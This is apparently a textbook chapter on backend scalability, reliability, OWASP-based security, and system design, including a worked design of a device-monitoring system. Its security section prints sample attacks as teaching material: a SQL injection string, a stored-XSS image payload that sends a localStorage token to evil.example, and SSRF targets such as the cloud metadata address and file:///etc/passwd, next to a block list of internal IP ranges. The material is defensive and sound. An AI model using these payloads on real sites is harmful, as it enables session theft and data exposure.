> **From the past:** In 2010 **Google** published a paper describing **Dapper**, the tracing system it ran across its own services. A single search could touch many servers, and when it was slow, nobody could tell which one was to blame by reading separate logs. Dapper attached a trace ID to each request, passed it along with every call, and recorded timed **spans** so engineers could see the whole tree of work for one request. To keep the cost low it recorded only a sample of requests. Twitter built the open-source **Zipkin** on the same ideas, and those ideas led, through later projects, to OpenTelemetry. The request ID you add to logs in this section is the small first step of the same idea.

## 9.13 Scalability

**Scalability** is the ability to handle more load (more users, more requests, more data) by adding resources, without redesigning the system.

### Vertical vs horizontal scaling

> **Difference:** **vertical vs horizontal scaling.** **Vertical scaling** (scaling *up*) means a bigger machine: more CPU cores, more RAM. It needs no code changes, but it has a ceiling, it gets expensive quickly, and one machine is still one point of failure. **Horizontal scaling** (scaling *out*) means more machines running copies of your app behind a load balancer. It has almost no ceiling and survives the loss of one machine, but your app must be designed for it.

```text
 VERTICAL                              HORIZONTAL
 ┌────────┐      ┌──────────────┐               ┌───────────────┐
 │ 2 CPU  │ ───► │   16 CPU     │               │ load balancer │
 │ 4 GB   │      │   64 GB      │               └─┬─────┬─────┬─┘
 └────────┘      └──────────────┘                 ▼     ▼     ▼
  one machine,     the same machine,             ┌──┐  ┌──┐  ┌──┐
  bigger                                         │A │  │B │  │C │
                                                 └──┘  └──┘  └──┘
```

> **Analogy:** Vertical scaling is hiring a faster doctor. Horizontal scaling is hiring more doctors and a receptionist to share the patients between them. Hiring more doctors only works if any doctor can treat any patient, which means the patient's notes must be in the shared records room, not in one doctor's pocket.

### Stateless servers

That last point is the key to horizontal scaling. A server is **stateless** if it keeps nothing important in its own memory or disk between requests. Any instance can handle any request, so the load balancer can send each request anywhere, and instances can be added, removed or restarted at any time.

| State | Wrong place (in the instance) | Right place (shared) |
|---|---|---|
| Logged-in sessions | A `Map` in memory | Redis, or stateless JWTs |
| Uploaded files | The local disk | S3 |
| Cache | A `Map` in memory | Redis |
| Rate-limit counters | Memory | Redis |
| Scheduled jobs | `setInterval` in every instance | One queue / one scheduler |
| Socket.IO rooms across instances | The default in-memory adapter | The Redis adapter |

> **Common mistake:** Running a `setInterval` or `@Cron()` job inside the API, then scaling to three instances. Now the nightly reminder SMS is sent **three times**. Scheduled work must run once: in a single dedicated worker, through a BullMQ repeatable job (Redis makes sure only one copy runs per schedule), or with a database lock.

### Load balancers

A **load balancer** receives all incoming traffic and forwards each request to one healthy instance. Common strategies are **round robin** (each instance in turn), **least connections** (the least busy instance), and **IP hash** (the same client always goes to the same instance). Load balancers also end TLS (so instances receive plain HTTP inside the private network), check instance health (section 9.14), and remove failing instances automatically.

WebSockets need extra care. Socket.IO's handshake can involve several HTTP requests that must reach the **same** instance, so the load balancer must use **sticky sessions**. And when a user on instance A emits an event to a room whose members are connected to instance B, the instances must share messages through the **Socket.IO Redis adapter**. Chapter 25 sets both up.

### Scaling the database

The API is easy to scale horizontally because it is stateless. The database is not: it **is** the state. In rough order, the steps professionals take are:

1. **Fix queries first.** Add the right indexes, remove N+1 query patterns, select only needed columns (Chapters 29 and 31). This often gives a 10× to 100× improvement for free.
2. **Use a connection pool.** Each PostgreSQL connection is a process using memory; limit them and share them (PgBouncer, Prisma's pool).
3. **Cache** hot, read-heavy data in Redis.
4. **Scale vertically.** A bigger database machine is often the cheapest next step.
5. **Read replicas.** Copies of the database that receive changes from the primary and serve read-only queries, such as reports and searches. Writes still go to the primary. Replicas lag slightly behind (usually milliseconds), so read-your-own-write screens should read from the primary.
6. **Partitioning** large tables (for example location history by day), and, much later, **sharding** (splitting data across several primaries).

### Back-of-the-envelope numbers

Professionals estimate load with simple arithmetic before choosing technology. Two useful facts: a day has 86,400 seconds (round to 100,000 for quick sums), and traffic is uneven, so **peak** load is often 2× to 5× the average.

```text
BloodBridge, a busy year:
  200,000 registered donors, 20,000 daily active users
  each active user makes ~30 API requests per day
  20,000 × 30 = 600,000 requests/day
  600,000 / 86,400 ≈ 7 requests/second on average
  peak (×5) ≈ 35 requests/second

  One NestJS instance handles hundreds of simple requests/second.
  Conclusion: 2 instances (for redundancy, not for load) are plenty.
```

> **Key idea:** Most apps never need "web scale". Two stateless API instances, one well-indexed PostgreSQL database with backups, and Redis will carry BloodBridge, Pillpoint or ScamShield a very long way. Scale because the numbers say so, not because a blog post did.

> **In one line:** Keep servers stateless so you can add more of them behind a load balancer, fix and cache the database before scaling it, and estimate load with arithmetic before you design.

> **Looking ahead:** Platforms such as Vercel, Cloudflare Workers and AWS Lambda already run code close to users and scale it up and down automatically, charging only for the time it runs. Expect more small apps to start on these platforms instead of a fixed server, and expect databases built for this model, with connection pooling over HTTP and read copies in several regions, to keep spreading. The rules in this section become stricter there: functions are stateless by design, and the database is still the part that does not scale for free. What to learn now: write stateless handlers, keep state in the database, cache or queue, and learn connection pooling so serverless functions do not exhaust your database.

## 9.14 Reliability

**Reliability** means the system keeps doing its job correctly, even when parts of it fail. And parts **will** fail: servers restart, networks drop packets, third-party APIs go down, disks fill up, someone deploys a bug.

### Measuring reliability: SLI, SLO and SLA

| Term | Meaning | Example |
|---|---|---|
| **SLI** (service level indicator) | A measurement | Percentage of requests that succeed in under 500 ms |
| **SLO** (service level objective) | Your internal target for an SLI | 99.9% of requests succeed in under 500 ms, per month |
| **SLA** (service level agreement) | A contract with a customer, with penalties | "99.5% uptime or the client gets a refund" |

"Three nines" (99.9%) allows about 43 minutes of downtime per month; "four nines" (99.99%) allows about 4 minutes. Each extra nine costs much more effort. A small app on one region of a good platform can reasonably promise 99.5% to 99.9%.

### Health checks

A **health check** is an endpoint that the load balancer, Docker or Kubernetes calls regularly to decide whether an instance should receive traffic.

> **Difference:** **liveness vs readiness.** A **liveness** check answers "is the process alive at all?"; if it fails, the platform **restarts** the instance. It should be trivial (return 200) and must not depend on the database, or a short database outage would restart every instance in a loop. A **readiness** check answers "can this instance serve requests right now?": are the database and Redis reachable? If it fails, the load balancer **stops sending traffic** to that instance until it recovers, without restarting it. NestJS provides both through `@nestjs/terminus` (Chapter 24).

### Timeouts, retries and circuit breakers

Every call over the network needs a **timeout**. Without one, a hung third-party API holds your request, its database connection and its memory forever, and soon every instance is stuck waiting.

Failed calls that might succeed a moment later (a timeout, a `503`) can be **retried**. Retries must use **exponential backoff** (wait longer each time) and **jitter** (a random extra delay), or thousands of clients retry in the same instant and knock the recovering service down again:

```typescript
// retry.ts
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

// Retry a failing call with exponential backoff and random jitter
export async function withRetry<T>(fn: () => Promise<T>, attempts = 4, baseMs = 200): Promise<T> {
  for (let attempt = 1; ; attempt++) {
    try {
      return await fn();
    } catch (err) {
      if (attempt >= attempts) throw err;              // give up: let the caller handle it
      const delay = baseMs * 2 ** (attempt - 1);       // 200, 400, 800 ...
      const jitter = Math.random() * delay;            // spread clients out
      console.warn(`attempt ${attempt} failed, retrying in ${Math.round(delay + jitter)} ms`);
      await sleep(delay + jitter);
    }
  }
}

// Fails twice, then succeeds
let n = 0;
const flaky = async () => { if (++n < 3) throw new Error("timeout"); return "sent"; };
console.log(await withRetry(flaky, 4, 10));            // two warnings, then "sent"
```

```typescript
// A timeout on fetch (Node 18+ and browsers)
const res = await fetch("https://maps.googleapis.com/...", { signal: AbortSignal.timeout(3000) });
```

Retry only **idempotent** operations (section 9.9), or use an **idempotency key**: the client sends a unique `Idempotency-Key` header with a `POST`, and the server stores the result under that key, so a retried "create donation" returns the first result instead of recording a second donation. Payment APIs such as Stripe work this way.

A **circuit breaker** goes one step further: after many failures in a row, it stops calling the failing service for a while and fails immediately (or uses a fallback), giving the service time to recover. If the SMS provider is down, BloodBridge can skip SMS and rely on push notifications until the breaker closes again.

> **Common mistake:** Retrying non-idempotent requests blindly. A mobile app that retries `POST /donations` after a timeout may record the same donation twice, because the first request actually succeeded and only the response was lost. Use idempotency keys for important `POST`s, or design the operation so a duplicate is detected (a unique constraint on `(donor_id, request_id)`).

### Backups and disaster recovery

The database is the one component whose loss is permanent. Two numbers describe how well you can recover:

- **RPO** (recovery point objective): how much data you can afford to lose. Daily backups mean an RPO of up to 24 hours. Continuous archiving of the PostgreSQL write-ahead log (point-in-time recovery, Chapter 29) brings it down to minutes.
- **RTO** (recovery time objective): how long recovery may take.

The **3-2-1 rule**: keep **3** copies of your data, on **2** different kinds of storage, with **1** copy off-site (another provider or region). Managed databases (Neon, Supabase, RDS, Railway) take automatic backups, but you should still export your own copy regularly (the backup script in section 3.14 does this).

> **Warning:** A backup you have never restored is not a backup; it is a hope. Schedule a **restore test**: restore last night's backup into a fresh database, run a few queries, and time it. Teams regularly discover during a real disaster that their backups were empty, corrupted or missing a table.

> **Tip:** **Graceful shutdown** is a small habit with a big effect. When the platform deploys a new version, it sends `SIGTERM` to the old instances. If they stop instantly, requests in progress fail. Handle `SIGTERM`: stop accepting new connections, finish current requests and jobs, close database connections, then exit (section 9.5; NestJS calls `app.enableShutdownHooks()`).

> **In one line:** Reliable systems expect failure: they check health, put timeouts on every call, retry safely with backoff, degrade gracefully, and practise restoring their backups.

> **From the past:** On 10 March 2021 a fire broke out at a data centre site in Strasbourg run by **OVHcloud**, a large French hosting company. One building was destroyed and a neighbouring one was damaged, and millions of websites went offline. Many customers had backups, but some of those backups were stored on the same site as the servers, so the fire destroyed both. Some of those customers lost their data for good. The lesson for you: the off-site copy in the 3-2-1 rule is the one that saves you from a fire, a flood or a failure of the whole provider, so keep at least one backup with a different provider or in a different region.

## 9.15 Security fundamentals

Security is not a feature you add at the end. It is a set of habits applied at every layer you have seen in this chapter. This section gives you the map; Chapter 24 implements most of it in NestJS, and Chapters 11, 16 and 17 cover the browser side.

> **The problem it solved:** In the early 2000s, web applications were being broken into with the same few mistakes again and again, and most developers had never been taught about them. In 2001 a volunteer community founded **OWASP** (originally the Open Web Application Security Project, now the Open Worldwide Application Security Project) to publish free security guidance. Its best-known document, the **OWASP Top 10**, first published in 2003 and updated every few years, lists the most critical risks to web applications based on real data from many organisations. The current edition is the **OWASP Top 10:2025**.

### HTTPS everywhere

Every connection must use TLS: browser to CDN, app to API, and ideally API to database and Redis too. Without it, anyone on the same Wi-Fi or any compromised router on the path can read and change traffic, including tokens and passwords (Chapter 2). Free certificates from Let's Encrypt (Chapter 35) and platforms that provide TLS automatically leave no excuse.

On top of HTTPS, send the **HSTS** header (`Strict-Transport-Security: max-age=31536000; includeSubDomains`), which tells browsers to refuse plain HTTP for your domain in future, even if a user types `http://`. The `helmet` middleware for Express and NestJS sets HSTS and other protective headers in one line.

### Validate input at the boundary

All data that crosses the trust boundary (section 9.1) is untrusted: request bodies, query strings, headers, uploaded files, webhooks from other services, even data you read back from a third-party API. Validate it **once, at the edge**, against a strict schema, before any business logic sees it.

- **Type and shape:** `lat` is a number between −90 and 90; `bloodGroup` is one of the 8 allowed values.
- **Size:** strings have maximum lengths; arrays have maximum items; the request body has a size limit.
- **Unknown fields rejected:** NestJS `ValidationPipe({ whitelist: true, forbidNonWhitelisted: true })` drops or rejects fields not in the DTO, which stops **mass assignment** attacks such as sending `"role": "admin"` in a profile update.

```typescript
// main.ts (NestJS)
app.useGlobalPipes(
  new ValidationPipe({
    whitelist: true,              // strip properties without decorators in the DTO
    forbidNonWhitelisted: true,   // or: reject the request if any are present
    transform: true,              // turn query strings into numbers, etc.
  }),
);
```

> **Difference:** **validation vs sanitisation vs escaping.** **Validation** rejects bad input ("this is not a valid phone number"). **Sanitisation** cleans input into an acceptable form (trimming spaces, removing HTML tags from a bio). **Escaping** (output encoding) makes data safe for the place it is **output** into: SQL parameters for the database, HTML escaping for a web page. You validate on the way in and escape on the way out; sanitising is a supplement, never a replacement for escaping.

### The OWASP Top 10:2025

| # | Risk | In plain words | Main defence |
|---|---|---|---|
| A01 | Broken Access Control | Users reach data or actions they should not (IDOR, missing role checks, SSRF) | Check authorisation on every request, per record; deny by default |
| A02 | Security Misconfiguration | Default passwords, debug mode in production, open S3 buckets, verbose errors | Hardened defaults, separate configs per environment, reviews |
| A03 | Software Supply Chain Failures | Malicious or vulnerable packages, compromised build tools | Lock files, `npm audit`, Dependabot, few and trusted dependencies |
| A04 | Cryptographic Failures | Plain HTTP, weak hashing, secrets stored unencrypted | TLS everywhere, Argon2id/bcrypt, standard libraries only |
| A05 | Injection | Untrusted data run as code: SQL, shell, NoSQL injection, XSS | Parameterised queries, escaping, never build commands from strings |
| A06 | Insecure Design | The design itself lacks a control: unlimited OTP attempts, no abuse limits | Threat modelling, rate limits, security in requirements |
| A07 | Authentication Failures | Weak passwords allowed, no brute-force protection, tokens that never expire | Rate limits, MFA, short tokens, rotation, secure password reset |
| A08 | Software or Data Integrity Failures | Trusting unsigned updates, data or webhooks; unsafe deserialisation | Verify signatures (e.g. webhook HMAC), integrity checks in CI |
| A09 | Security Logging and Alerting Failures | Attacks happen and nobody notices | Log auth events and access denials; alert on spikes |
| A10 | Mishandling of Exceptional Conditions | Errors that leak details, fail open, or leave state half-changed | Central error handling, fail closed, transactions |

You do not need to memorise the numbers. You should be able to explain the most common attacks below, because interviewers ask about them constantly.

### Injection, and SQL injection in particular

**Injection** happens when untrusted data is pasted into something that will be **interpreted as code**: a SQL query, a shell command, an HTML page.

```typescript
// npm i pg
import { Pool } from "pg";
const pool = new Pool({ connectionString: process.env.DATABASE_URL });

// WRONG: the user's text becomes part of the SQL itself
async function findByCityUnsafe(city: string) {
  return pool.query(`SELECT * FROM donors WHERE city = '${city}'`);
}
// city = "x' OR '1'='1"  →  SELECT * FROM donors WHERE city = 'x' OR '1'='1'
// Every donor's private data is returned. Worse inputs can delete tables.

// RIGHT: a parameterised query. $1 is sent separately and is ONLY ever data.
async function findByCity(city: string) {
  return pool.query("SELECT id, name, blood_group FROM donors WHERE city = $1", [city]);
}
```

Prisma's normal methods (`findMany`, `create`) are always parameterised. With raw SQL, use the tagged template `prisma.$queryRaw\`... ${value}\`` (safe), never `prisma.$queryRawUnsafe` with string concatenation. The same rule holds in Python: `cursor.execute("... WHERE city = %s", (city,))`, never an f-string. Chapter 28 covers this in depth.

### XSS (cross-site scripting)

**XSS** is injection into a **web page**: an attacker gets their JavaScript to run in another user's browser, where it can read the page, act as the user, and steal any token stored in `localStorage`.

```tsx
// React escapes text by default: this is SAFE, the script is shown as text
<p>{donor.bio}</p>

// This is DANGEROUS: raw HTML from a user is inserted into the page
<p dangerouslySetInnerHTML={{ __html: donor.bio }} />
// bio = '<img src=x onerror="fetch(`https://evil.example/?t=${localStorage.token}`)">'
```

Defences: let the framework escape output (React, Flutter web and Next.js do by default), avoid `dangerouslySetInnerHTML` or sanitise with a library such as DOMPurify first, keep tokens in `HttpOnly` cookies, and add a **Content-Security-Policy** header that blocks inline and unknown scripts.

### CSRF (cross-site request forgery)

**CSRF** tricks a logged-in user's browser into sending a request to your site from **another** site. If your site uses cookie sessions, the browser attaches the cookie automatically, so a hidden form on `evil.example` that posts to `bloodbridge.pk/account/delete` would run with the victim's session.

Defences: set cookies with `SameSite=Lax` or `Strict` (modern browsers default to `Lax`), require a **CSRF token** (a random value in the form that the other site cannot know) for state-changing requests, and never change data on `GET`. APIs authenticated only with an `Authorization: Bearer` header are not exposed to classic CSRF, because browsers never add that header automatically. Mobile apps are not exposed either.

> **Difference:** **XSS vs CSRF.** In **XSS**, the attacker's code runs **inside your site** in the victim's browser and can do anything the page can. In **CSRF**, the attacker's site makes the victim's browser **send a request** to your site, but cannot read the response. XSS is usually worse: a site with an XSS hole can defeat CSRF tokens too. Escaping output stops XSS; SameSite cookies and CSRF tokens stop CSRF.

### Broken authentication and IDOR

You met both in section 9.6. Broken authentication includes allowing `123456` as a password, unlimited login attempts, password-reset links that never expire or can be guessed, and tokens without expiry. **IDOR** is changing an ID in a request to access someone else's record. Both are prevented by habits: rate limits and strong hashing for the first, an ownership check on every record for the second.

### SSRF (server-side request forgery)

**SSRF** happens when your server fetches a URL that a user provides, and the attacker gives a URL that points **inside** your network. Your server, which can reach internal services the attacker cannot, makes the request for them.

> **Real-world example:** ScamShield AI could offer "paste a suspicious link and we will check the page". If the FastAPI backend simply downloads whatever URL it receives, an attacker submits `http://169.254.169.254/latest/meta-data/`. On many cloud servers that address is the **instance metadata service**, which can return temporary cloud credentials. Other targets are `http://localhost:6379` (Redis) or the admin panel on a private IP. Fetching user-supplied URLs is a classic SSRF risk and must be guarded.

```typescript
// ssrf-guard.ts: check a user-supplied URL before the server fetches it
import { lookup } from "node:dns/promises";
import { BlockList } from "node:net";

// Private, loopback, link-local (cloud metadata) and other internal ranges
const blocked = new BlockList();
blocked.addSubnet("10.0.0.0", 8);
blocked.addSubnet("172.16.0.0", 12);
blocked.addSubnet("192.168.0.0", 16);
blocked.addSubnet("127.0.0.0", 8);
blocked.addSubnet("169.254.0.0", 16);      // includes 169.254.169.254, cloud metadata
blocked.addSubnet("0.0.0.0", 8);
blocked.addAddress("::1", "ipv6");
blocked.addSubnet("fc00::", 7, "ipv6");    // private IPv6
blocked.addSubnet("fe80::", 10, "ipv6");   // link-local IPv6

export async function assertSafeUrl(raw: string): Promise<URL> {
  const url = new URL(raw);                                  // throws on garbage
  if (url.protocol !== "https:" && url.protocol !== "http:") {
    throw new Error("Only http and https links can be checked"); // no file://, gopher://
  }
  // Resolve the name ourselves and check every address it points to
  const addresses = await lookup(url.hostname, { all: true });
  for (const { address, family } of addresses) {
    if (blocked.check(address, family === 6 ? "ipv6" : "ipv4")) {
      throw new Error("Link points to an internal address");
    }
  }
  return url;
}

// assertSafeUrl("https://example.com/x")                      → ok
// assertSafeUrl("http://169.254.169.254/latest/meta-data/")   → blocked
// assertSafeUrl("http://localhost:5432")                      → blocked
// assertSafeUrl("file:///etc/passwd")                         → blocked
```

This is a good first layer, not a complete one. Also turn off automatic redirects (or check every redirect target the same way), set a short timeout and a maximum response size, and, for the strongest protection, run URL fetching in a separate service whose network cannot reach anything internal.

### A short list of everyday habits

- Use HTTPS everywhere and send HSTS; use `helmet` for security headers.
- Validate every input with a schema; reject unknown fields.
- Parameterise every query; never build SQL, shell commands or HTML from strings.
- Hash passwords with Argon2id or bcrypt; short access tokens, rotating refresh tokens.
- Check authorisation per record on every endpoint; deny by default.
- Rate-limit login, OTP, password reset and anything that costs money.
- Keep secrets out of Git and out of clients; least privilege for every key and database user.
- Keep dependencies updated (`npm audit`, Dependabot) and few.
- Return generic errors; log details with request IDs; alert on spikes of `401`, `403` and `429`.

> **In one line:** Security is HTTPS, strict input validation, parameterised queries, escaped output, strong authentication, per-record authorisation and careful secrets, applied at every layer, every time.

> **Looking ahead:** Apps that send user text to a language model face a new kind of injection. In **prompt injection**, text hidden in a message, web page or uploaded file tells the model to ignore its instructions, and OWASP already publishes a separate Top 10 list for LLM applications with prompt injection near the top. Unlike SQL injection, there is no parameterised query that fully fixes it today. Expect more apps to give AI agents real tools such as sending email or changing records, which makes this risk larger, and expect security reviews to ask what an agent can do if it is tricked. What to learn now: treat model output as untrusted input, give AI features the least privilege they need, and keep a human approval step for actions that are hard to undo.

## 9.16 A method for system design

A **system design** task asks you to design a whole system at the level of this chapter: building blocks, data, APIs and trade-offs. You will do it in interviews and, more importantly, at the start of every real project. A structured method stops you from drawing boxes at random.

> **Tip:** In an interview, talk through each step aloud, write numbers down, and ask questions. Interviewers judge how you reason about **trade-offs** much more than whether you name a particular database. There is no single correct design.

| Step | Question | Output |
|---|---|---|
| **1. Requirements** | What must it do (functional)? How well (non-functional: latency, availability, consistency, security)? What is out of scope? | A short list of features and targets |
| **2. Estimates** | How many users, requests per second, reads vs writes, data per day? | Numbers that drive choices |
| **3. API** | Which endpoints and events do clients use? | `POST /...`, `GET /...`, socket events |
| **4. Data model** | Which entities, relationships, access patterns, indexes? | Tables and keys |
| **5. High-level design** | Which building blocks, and how do they connect? | A diagram |
| **6. Deep dives** | The two or three hardest parts in detail | Detailed flows |
| **7. Bottlenecks and failures** | What breaks first at 10× load? What if X goes down? | Scaling and reliability plan |
| **8. Trade-offs** | What did you choose, what did you give up, and why? | A clear justification |

> **Difference:** **functional vs non-functional requirements.** **Functional** requirements say **what** the system does: "a hospital can create a blood request", "an admin can lock a device remotely". **Non-functional** requirements say **how well**: "p95 latency under 300 ms", "locations appear on the map within 5 seconds", "99.9% availability", "location data deleted after 30 days". Non-functional requirements decide most of the architecture.

## 9.17 Worked example: designing NOX

Here is the method applied in full to the reader's own project, as you might present it in a 45-minute interview. The prompt: *"Design a nationwide live monitoring system: devices report GPS location, operators watch them on a live map, the system raises alerts, and operators can lock or unlock a device remotely."*

### Step 1: requirements

Functional:

- Devices (Flutter app on phones) send their GPS location regularly.
- Operators see devices on a live map, and the history (trail) of a device for a chosen period.
- Alerts: a device leaves its allowed area (**geofence**), goes offline for more than 10 minutes, or its battery is low.
- Operators can send **lock** and **unlock** commands; the device must confirm.
- Operators belong to organisations and may only see their own organisation's devices.

Non-functional:

- A location appears on the operator's map within **5 seconds**.
- Alerts are raised within **30 seconds**.
- Lock commands are delivered within seconds if the device is online, and as soon as it reconnects if not. They must never be lost or applied twice.
- Location history kept for **30 days**, then deleted (privacy).
- High availability for ingestion; a short delay in history queries is acceptable.

Out of scope for now: billing, video, analytics dashboards.

### Step 2: estimates

```text
Devices:            20,000 active
Update interval:    every 10 s while moving (less when still)
Writes:             20,000 / 10 = 2,000 location updates per second
                    peak (rush hour, ×2) ≈ 4,000 per second
Message size:       ~100 bytes (deviceId, lat, lng, speed, battery, time)
Inbound bandwidth:  4,000 × 100 B = 400 KB/s   (small)
Rows per day:       2,000 × 86,400 ≈ 173 million
Storage per day:    173 M × ~100 B ≈ 17 GB (plus indexes)
30-day retention:   ≈ 500 GB of history
Operators online:   ~500, each watching tens to hundreds of devices
```

The estimates already tell us the hard part: **writes**. 2,000–4,000 inserts per second and 500 GB of history are well beyond "one table in a small database, no thought needed". Reads of the **latest** location are frequent and must be fast. Commands are rare but must be reliable.

### Step 3: API and events

```text
Device (Flutter)                          Operator (Next.js dashboard)
──────────────────                        ─────────────────────────────
WS  connect  (auth: device token)         WS  connect  (auth: operator JWT)
WS  emit  "location"  {lat,lng,...}       WS  emit  "watch"  {groupId}
WS  on    "command"   {id,type}           WS  on    "location" {deviceId,...}
WS  emit  "command:ack" {id,result}       WS  on    "alert"    {...}
POST /v1/devices/register                 GET  /v1/devices?groupId=
POST /v1/locations/batch  (offline        GET  /v1/devices/:id/history?from=&to=
     buffer upload)                       POST /v1/devices/:id/commands {type}
                                          GET  /v1/alerts?status=open
```

Devices use a **WebSocket** (Socket.IO) because they send data often and must receive commands instantly. A plain HTTP **batch** endpoint lets a device upload locations it recorded while offline.

### Step 4: data model

```text
organisations (id, name)
operators     (id, organisation_id, email, password_hash, role)
devices       (id, organisation_id, name, fcm_token, status,
               last_seen_at, last_lat, last_lng, battery)
geofences     (id, organisation_id, name, area GEOGRAPHY(POLYGON))
locations     (device_id, recorded_at, lat, lng, speed, battery)
               PARTITION BY RANGE (recorded_at), one partition per day
               index (device_id, recorded_at)
alerts        (id, device_id, type, status, created_at, resolved_at)
commands      (id, device_id, type, status: pending|sent|acked|failed,
               created_by, created_at, acked_at)
```

Two decisions stand out. First, `locations` is **partitioned by day**: each day is its own physical table, so deleting data older than 30 days is a fast `DROP` of one partition instead of a slow `DELETE` of 173 million rows, and queries for one day only touch one partition. (A PostgreSQL extension such as TimescaleDB automates this; Chapter 29 covers partitioning.) Second, the **latest** location is stored separately from the history, so the live map never scans the big table.

### Step 5: high-level design

```text
 ┌──────────────┐                               ┌────────────────────┐
 │ Device app   │                               │ Operator dashboard │
 │ (Flutter)    │                               │ (Next.js)          │
 └──────┬───────┘                               └─────────┬──────────┘
        │ WebSocket (location, command, ack)              │ HTTPS + WS
        ▼                                                 ▼
 ┌───────────────────────────────────────────────────────────────────┐
 │        Load balancer  (TLS, sticky sessions for Socket.IO)        │
 └───────┬────────────────────────────┬──────────────────────┬───────┘
         ▼                            ▼                      ▼
 ┌───────────────┐            ┌───────────────┐      ┌───────────────┐
 │ Gateway (WS)  │  ×N        │ Gateway (WS)  │      │ REST API      │
 │ NestJS        │◄──────────►│ NestJS        │      │ NestJS        │
 └──┬─────────┬──┘ Redis      └──┬─────────┬──┘      └──┬─────────┬──┘
    │         │    adapter       │         │            │         │
    │         ▼                  │         ▼            │         │
    │   ┌───────────────────────────────────────┐       │         │
    │   │ Redis: latest location per device,    │◄──────┘         │
    │   │ online status (TTL), pub/sub, queues  │                 │
    │   └──────────────────┬────────────────────┘                 │
    │                      ▼                                      │
    │             ┌──────────────────┐                            │
    └────────────►│ Ingest workers   │ batch insert every second  │
     queue        │ + alert engine   │──────────┐                 │
                  └──────────────────┘          ▼                 ▼
                                       ┌──────────────────────────────┐
                                       │ PostgreSQL + PostGIS         │
                                       │ locations (daily partitions),│
                                       │ devices, alerts, commands    │
                                       └──────────────────────────────┘
                          FCM ◄── command fallback for offline devices
```

### Step 6: deep dives

**Location ingestion.** When a device emits `location`, the gateway does only three fast things: validates the payload (coordinates in range, timestamp not in the future, device belongs to the token), writes the **latest** position to Redis (`HSET device:123 lat ... lng ... ts ...` plus a key `online:123` with a 60-second TTL), and broadcasts it to the Socket.IO room `org:45` that the device's operators have joined. Then it pushes the point onto a queue. **Ingest workers** take points in batches of a few hundred and insert them into the `locations` partition with one multi-row `INSERT`. Batching turns 2,000 tiny transactions per second into a handful of large ones, which PostgreSQL handles comfortably.

**Reducing load at the source.** The Flutter app sends every 10 seconds only while moving, every few minutes when still, and skips points less than about 20 metres from the last one sent. This alone can cut writes by more than half and saves the phone's battery. The app also buffers points while offline and uploads them through the batch endpoint later.

**Alerts.** The alert engine runs inside the ingest workers. For each point it checks the device's geofences with PostGIS (`ST_Contains(area, point)`), caching each organisation's geofences in memory because they rarely change. Offline detection uses the Redis keys: a scheduled job every 30 seconds finds devices whose `online:` key expired and that are not yet marked offline. A new alert is saved, broadcast to the organisation's operators, and, for serious alerts, pushed via FCM to supervisors' phones. Alerts are **deduplicated**: one open "outside geofence" alert per device, not one per location point.

**Remote lock and unlock.** This is the part that must be **reliable**:

```text
1. Operator: POST /devices/123/commands {type:"lock"}
   API: check operator's organisation owns device 123 (no IDOR!)
        INSERT commands (status 'pending') ─► returns command id 9001
2. API publishes "command 9001 for device 123" via Redis
3. The gateway holding device 123's socket emits "command" {id:9001}
   If the device is offline: send an FCM data message to wake the app
4. Device locks, then emits "command:ack" {id:9001, result:"locked"}
5. Gateway: UPDATE commands SET status='acked' WHERE id=9001
            AND status <> 'acked'      ← applying twice changes nothing
   Operator's dashboard receives "command:updated"
6. On every reconnect, the device asks for its pending commands
7. A job marks commands 'failed' if not acked within N minutes,
   and raises an alert for the operator
```

The database row is the source of truth for the command's state, so nothing is lost if a gateway restarts. The command has an ID, so the device can ignore one it has already applied (idempotency). Socket.IO gives speed; FCM and the "pending commands on reconnect" step give delivery even when the socket is down.

**Security.** Devices authenticate with a per-device token that can be revoked; operators with JWTs and RBAC (viewer, operator, admin). Every socket room join and every REST call checks the organisation, so one company can never watch another's devices. Location data is personal data: TLS everywhere, 30-day deletion, and an audit log of who sent which lock command.

### Step 7: bottlenecks and failures

| What happens | Effect | Mitigation |
|---|---|---|
| Load grows 10× (40,000 writes/s) | PostgreSQL inserts become the limit | Larger batches, more workers, faster disks; move history to a time-series store; downsample old points |
| One gateway instance dies | Its devices disconnect | Socket.IO clients reconnect automatically to another instance; the load balancer removes the dead one |
| Redis goes down | No live broadcast, no queue | Managed Redis with a replica; devices keep buffering locally and upload later |
| PostgreSQL primary fails | No history writes, no commands | Managed failover to a standby; the queue holds points until the database returns |
| A deploy restarts all gateways at once | 20,000 devices reconnect together | Rolling deploys; clients reconnect with randomised backoff (jitter) |
| A bug floods updates from one device | Wasted capacity | Per-device rate limit at the gateway |

### Step 8: trade-offs to state aloud

- **Socket.IO instead of MQTT.** MQTT is a protocol built for IoT devices and would also fit. Socket.IO was chosen because the team already uses it in NestJS and Flutter, and it serves the operator dashboard too. For hundreds of thousands of devices, MQTT with a dedicated broker would deserve a second look.
- **PostgreSQL with daily partitions instead of a separate time-series database.** One database to operate and back up, PostGIS for geofences, and good enough at this scale. The cost is careful tuning of write throughput.
- **Eventual consistency for history.** The live map is updated from Redis immediately, while the history table may be a second or two behind because of batching. That is acceptable for this product, and it is what makes high write rates cheap.
- **A modular monolith, deployed as two roles.** The same NestJS codebase runs as "gateway" instances and "worker" instances (selected by an environment variable), so there is one codebase and one set of models, but each role scales separately.

> **Key idea:** A good system design answer is not a big diagram. It is a chain of reasoning: these requirements and these numbers lead to these choices, which have these costs, and here is how the system behaves when something fails.

## 9.18 Putting it all together: one urgent request in BloodBridge

To finish, here is one feature followed through every building block of this chapter. A staff member at a hospital in Gujrat needs two units of O− blood within three hours.

1. **Client.** She fills in the "New request" form in the Next.js dashboard. Zod checks the form immediately for good user experience (section 9.1).
2. **Network.** The browser sends `POST https://api.bloodbridge.pk/v1/requests` over HTTPS. HSTS guarantees it cannot be downgraded to HTTP (section 9.15). Her `HttpOnly`, `SameSite` session cookie goes with it (section 9.6).
3. **Load balancer.** It ends TLS, picks a healthy instance based on readiness checks, and forwards the request (sections 9.13 and 9.14).
4. **Middleware.** The API assigns request ID `a7c3...`, applies `helmet` headers, and checks the rate limit for her user ID in Redis (sections 9.5 and 9.11).
5. **Guards.** The JWT/session guard identifies her as user 412; the roles guard confirms `hospital_staff` (section 9.6).
6. **Validation.** `ValidationPipe` checks the DTO: blood group is one of the 8 values, units between 1 and 10, unknown fields rejected (section 9.15).
7. **Controller → service.** The controller passes the DTO and her user to `RequestsService.create`. The service takes the hospital ID from **her account in the database**, not from the request body (section 9.1), and applies the rules.
8. **Repository → PostgreSQL.** In one transaction, the repository inserts the request and an audit row, using parameterised queries through Prisma (sections 9.4 and 9.15).
